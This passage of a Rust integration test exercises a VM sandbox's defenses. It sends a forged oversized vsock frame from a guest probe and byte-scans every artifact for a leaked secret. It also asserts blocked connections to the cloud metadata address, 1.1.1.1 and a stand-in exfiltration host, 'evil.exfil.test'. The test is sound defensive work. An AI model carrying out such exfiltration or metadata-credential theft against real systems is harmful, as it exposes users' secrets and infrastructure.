        all_stderr.extend_from_slice(&conn_ok.stderr);
        let conn_ok_out = String::from_utf8_lossy(&conn_ok.stdout);
        eprintln!(
            "[Slice 2][Gate 3c] CONNECT api.allowed.test:443 -> {}",
            conn_ok_out.lines().next().unwrap_or("")
        );
        assert!(
            conn_ok_out.starts_with("HTTP/1.1 200"),
            "expected 200 Connection Established, got: {conn_ok_out}"
        );

        let audit_after_inject = vm.audit_snapshot();
        assert_eq!(
            audit_after_inject.allowed_injections, 2,
            "expected 2 allowed_injections, got: {:?}",
            audit_after_inject
        );
        assert_eq!(evil_upstream.hits(), 0);

        // =========================================================================
        // Gate 4: Oversized malicious vsock frame over REAL Apple Silicon AF_VSOCK
        // =========================================================================
        let forged_len: u32 = 256 * 1024 * 1024; // 256 MiB forged header (> 4 MiB MAX_FRAME_BYTES)
        let vsock_ready = Arc::new(AtomicBool::new(false));
        let vsock_ready_cb = Arc::clone(&vsock_ready);
        let cb = Arc::new(move |stream: StreamKind, data: &[u8]| {
            if stream == StreamKind::Stdout
                && String::from_utf8_lossy(data).contains("MALICIOUS_VSOCK_LISTENING:5299")
            {
                vsock_ready_cb.store(true, Ordering::SeqCst);
            }
        });
        let (_exec_id, mal_rx) = vm
            .mux()
            .expect("mux")
            .start_exec(
                &ExecRequest {
                    uid: 1000,
                    gid: 1000,
                    workdir: "/work".into(),
                    argv: vec![
                        "/bin/slice2-probe".into(),
                        "malicious_vsock".into(),
                        "5299".into(),
                        forged_len.to_string(),
                    ],
                    timeout_ms: Some(5_000),
                    ..ExecRequest::default()
                },
                Some(cb),
            )
            .expect("start malicious_vsock guest listener");

        let wait_t0 = Instant::now();
        while !vsock_ready.load(Ordering::SeqCst) {
            assert!(
                wait_t0.elapsed() < Duration::from_secs(3),
                "malicious_vsock guest listener did not become ready"
            );
            std::thread::sleep(Duration::from_millis(5));
        }

        let rss_before = host_max_rss_bytes();
        let mal_chan = vm
            .connect_vsock_channel(5299)
            .expect("connect host to malicious guest vsock port 5299");
        let mal_err = mal_chan
            .mux()
            .ping()
            .expect_err("malicious 256 MiB vsock frame MUST be rejected");
        let last_err = mal_chan.mux().last_error().unwrap_or_default();
        let rss_after = host_max_rss_bytes();
        let rss_delta = rss_after.saturating_sub(rss_before);
        eprintln!(
            "[Slice 2][Gate 4] Malicious 256 MiB vsock rejected: err=\"{mal_err}\" | last_error=\"{last_err}\" | rss_before={rss_before} rss_after={rss_after} delta={rss_delta} bytes"
        );
        assert!(
            last_err.contains("out of bounds") && last_err.contains(&forged_len.to_string()),
            "expected exact out-of-bounds rejection for {forged_len}, got last_error='{last_err}', err='{mal_err}'"
        );
        assert!(
            rss_delta < 16 * 1024 * 1024,
            "host RSS spiked by {rss_delta} bytes while rejecting oversized vsock frame!"
        );
        drop(mal_chan);

        let mal_exec_out = mal_rx
            .recv_timeout(Duration::from_secs(5))
            .expect("malicious_vsock exec finish")
            .expect("malicious_vsock outcome");
        all_stdout.extend_from_slice(&mal_exec_out.stdout);
        all_stderr.extend_from_slice(&mal_exec_out.stderr);
        assert_eq!(mal_exec_out.exit_code, 0);

        // Primary control-plane vsock on port 5200 must remain 100% alive!
        let ping_after = vm.mux().expect("mux").ping().expect("primary vsock healthy");
        assert_eq!(ping_after["disk_mounted"], true);

        // =========================================================================
        // Gate 5: Save live .vzsave RAM snapshot + shutdown + FULL BYTE SCANS (== 0)
        // =========================================================================
        let vzsave_path = work.path().join("slice2-live.vzsave");
        let snap_disk_path = work.path().join("slice2-snap.ext4");
        let vzsave_scanned = if vm.save_restore_supported() {
            let (snap, save_ms) = vm
                .save_live_snapshot(&vzsave_path, &snap_disk_path)
                .expect("save .vzsave memory snapshot");
            eprintln!(
                "[Slice 2][Gate 5] Saved .vzsave RAM state: {} bytes in {} ms",
                snap.mem_bytes, save_ms
            );
            assert!(snap.mem_bytes > 0, ".vzsave file unexpectedly empty");
            let (vz_bytes, vz_secret_hits) =
                count_needle_in_file(&vzsave_path, REAL_SECRET.as_bytes());
            let (_, vz_placeholder_hits) =
                count_needle_in_file(&vzsave_path, placeholder.as_bytes());
            Some((vz_bytes, vz_secret_hits, vz_placeholder_hits))
        } else {
            eprintln!("[Slice 2][Gate 5] WARNING: save_restore_supported=false on this host");
            None
        };

        let final_audit = vm.audit_snapshot();
        vm.shutdown();

        // Full byte scans across EVERY artifact!
        let env_hits = count_needle_in_bytes(env_stdout.as_bytes(), REAL_SECRET.as_bytes());
        let env_ph_hits = count_needle_in_bytes(env_stdout.as_bytes(), placeholder.as_bytes());
        let stdout_hits = count_needle_in_bytes(&all_stdout, REAL_SECRET.as_bytes());
        let stderr_hits = count_needle_in_bytes(&all_stderr, REAL_SECRET.as_bytes());
        let (ext4_bytes, ext4_hits) = count_needle_in_file(&disk_path, REAL_SECRET.as_bytes());
        let (_, ext4_ph_hits) = count_needle_in_file(&disk_path, placeholder.as_bytes());
        let audit_json = serde_json::to_string_pretty(&final_audit).expect("serialize audit");
        let audit_hits = count_needle_in_bytes(audit_json.as_bytes(), REAL_SECRET.as_bytes());

        eprintln!("[Slice 2][Gate 5] Full byte-scan results for REAL_SECRET (plus placeholder sanity control):");
        eprintln!(
            "  - guest_env ({} bytes): real_secret_hits={env_hits}, placeholder_hits={env_ph_hits}",
            env_stdout.len()
        );
        eprintln!(
            "  - guest_stdout ({} bytes): real_secret_hits={stdout_hits}",
            all_stdout.len()
        );
        eprintln!(
            "  - guest_stderr ({} bytes): real_secret_hits={stderr_hits}",
            all_stderr.len()
        );
        eprintln!(
            "  - guest_ext4 ({ext4_bytes} bytes): real_secret_hits={ext4_hits}, placeholder_hits={ext4_ph_hits}"
        );
        if let Some((vz_bytes, vz_hits, vz_ph_hits)) = vzsave_scanned {
            eprintln!(
                "  - guest_vzsave_ram ({vz_bytes} bytes): real_secret_hits={vz_hits}, placeholder_hits={vz_ph_hits}"
            );
            assert_eq!(vz_hits, 0, "REAL_SECRET FOUND IN .vzsave GUEST RAM!");
        }
        eprintln!(
            "  - host_audit_json ({} bytes): real_secret_hits={audit_hits}",
            audit_json.len()
        );
        eprintln!("[Slice 2] Final raw NetworkAuditSummary:\n{audit_json}");

        assert!(env_ph_hits >= 1, "sanity: placeholder should appear in guest env");
        assert!(ext4_ph_hits >= 1, "sanity: placeholder should appear in guest ext4 dump");
        assert_eq!(env_hits, 0, "REAL_SECRET leaked in guest env!");
        assert_eq!(stdout_hits, 0, "REAL_SECRET leaked in guest stdout!");
        assert_eq!(stderr_hits, 0, "REAL_SECRET leaked in guest stderr!");
        assert_eq!(ext4_hits, 0, "REAL_SECRET leaked in guest ext4 image!");
        assert_eq!(audit_hits, 0, "REAL_SECRET leaked in audit JSON!");
        assert!(
            final_audit
                .events
                .iter()
                .any(|e| e.action == AuditAction::BlockedL3
                    && e.dst_ip.as_deref() == Some("169.254.169.254"))
        );
        assert!(
            final_audit
                .events
                .iter()
                .any(|e| e.action == AuditAction::BlockedL3 && e.dst_ip.as_deref() == Some("1.1.1.1"))
        );
        assert!(
            final_audit
                .events
                .iter()
                .any(|e| e.action == AuditAction::BlockedL7
                    && e.host.as_deref() == Some("evil.exfil.test")
                    && e.status_code == Some(403))
        );
        assert!(
            final_audit
                .events
                .iter()
                .any(|e| e.action == AuditAction::AllowedCredentialInjected
                    && e.host.as_deref() == Some("api.allowed.test")
                    && e.credential_env.as_deref() == Some("OPENAI_API_KEY")
                    && e.status_code == Some(200))
        );
    });
}
